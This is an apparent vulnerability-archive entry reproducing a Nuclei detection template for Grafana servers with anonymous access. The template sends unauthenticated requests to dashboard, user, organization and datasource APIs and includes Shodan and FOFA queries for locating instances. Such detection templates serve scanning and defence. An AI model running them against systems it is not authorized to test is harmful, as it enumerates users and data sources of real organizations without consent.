---
title: 'grafana-unauth-access: Grafana Unauthenticated Access'
cve: ''
severity: 高危
type: ''
vendor: grafana
product: Grafana
published: '2026-01-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/grafana-unauth-access.yaml
biupoc_url: https://poc.biu.life/ti/vadtuq2ExOS48HUn73GaC-HjoUqQk7jcFLPwsqJo4jFP6We2P95bboEUvrkM5HgeynSvUyah2B-PJBomtCyviyB0
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/grafana-unauth-access.yaml
- https://pentest-tools.com/vulnerabilities-exploits/grafana-unauthenticated-access_28511
- https://s4e.io/tools/grafana-unauthenticated-access-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://grafana.com/docs/grafana/latest/setup-grafana/configure-access/configure-authentication/anonymous-auth/
- https://unit42.paloaltonetworks.com/new-bola-vulnerability-grafana/
- https://www.sentinelone.com/vulnerability-database/cve-2025-3260/
---

# grafana-unauth-access: Grafana Unauthenticated Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vadtuq2ExOS48HUn73GaC-HjoUqQk7jcFLPwsqJo4jFP6We2P95bboEUvrkM5HgeynSvUyah2B-PJBomtCyviyB0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Grafana
- **收录日期**：2026-01-09
- **PoC 状态**：Public

## 描述

Detects Grafana instances configured with anonymous access enabled, allowing unauthenticated users to access dashboards, data sources, organization info, and potentially sensitive monitoring data without any credentials.

## PoC

```yaml
id: grafana-unauth-access

info:
  name: Grafana Unauthenticated Access
  author: ritikchaddha
  severity: high
  description: |
    Detects Grafana instances configured with anonymous access enabled, allowing unauthenticated users to access dashboards, data sources, organization info, and potentially sensitive monitoring data without any credentials.
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-306
  metadata:
    verified: true
    max-request: 7
    shodan-query: title:"Grafana"
    fofa-query: title="Grafana"
  tags: grafana,misconfig,unauth,exposure,dashboard,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/search?type=dash-db"
      - "{{BaseURL}}/api/dashboards/home"
      - "{{BaseURL}}/dashboard"
      - "{{BaseURL}}/api/org"
      - "{{BaseURL}}/api/users"
      - "{{BaseURL}}/api/datasources"
      - "{{BaseURL}}/api/frontend/settings"

    stop-at-first-match: true
    matchers-condition: or
    matchers:
      - type: dsl
        name: dashboards-exposed
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "dashboards:read", "name\":\"Dashboard list")'
        condition: and

      - type: dsl
        name: dashboard-search-exposed
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"uid\"", "\"title\"")'
          - 'contains_any(body, "\"type\":\"dash-db\"", "\"folderTitle\"")'
        condition: and

      - type: dsl
        name: home-dashboard-exposed
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"dashboard\"", "\"meta\"")'
        condition: and

      - type: dsl
        name: organization-info-exposed
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"id\"", "\"name\"")'
          - 'contains_any(body, "\"address\"", "\"orgId\"")'
        condition: and

      - type: dsl
        name: users-list-exposed
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_any(body, "\"login\"", "\"email\"")'
          - 'contains_any(body, "\"isAdmin\"", "\"authLabels\"")'
        condition: and

      - type: dsl
        name: datasources-exposed
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"type\"", "\"url\"")'
          - 'contains_any(body, "\"database\"", "\"access\"")'
        condition: and

      - type: dsl
        name: frontend-settings-exposed
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_any(body, "\"allowOrgCreate\"", "\"authProxyEnabled\"")'
          - 'contains_any(body, "\"buildInfo\"", "\"datasources\"")'
        condition: and
# digest: 4a0a004730450221009495779a49071a13b9c789ac22b6c19baaf5805e9548bdb824ca8f13b04ffdaf022059a59cf03c846aeaf3c8684e7d4d613432aa7456e14b690832e1eb5d9807c944:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_grafana-unauth-access-grafana-unauthenticated-access.yaml`](../../pocs/2026/2026_grafana-unauth-access-grafana-unauthenticated-access.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/grafana-unauth-access.yaml
- https://pentest-tools.com/vulnerabilities-exploits/grafana-unauthenticated-access_28511
- https://s4e.io/tools/grafana-unauthenticated-access-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://grafana.com/docs/grafana/latest/setup-grafana/configure-access/configure-authentication/anonymous-auth/
- https://unit42.paloaltonetworks.com/new-bola-vulnerability-grafana/
- https://www.sentinelone.com/vulnerability-database/cve-2025-3260/
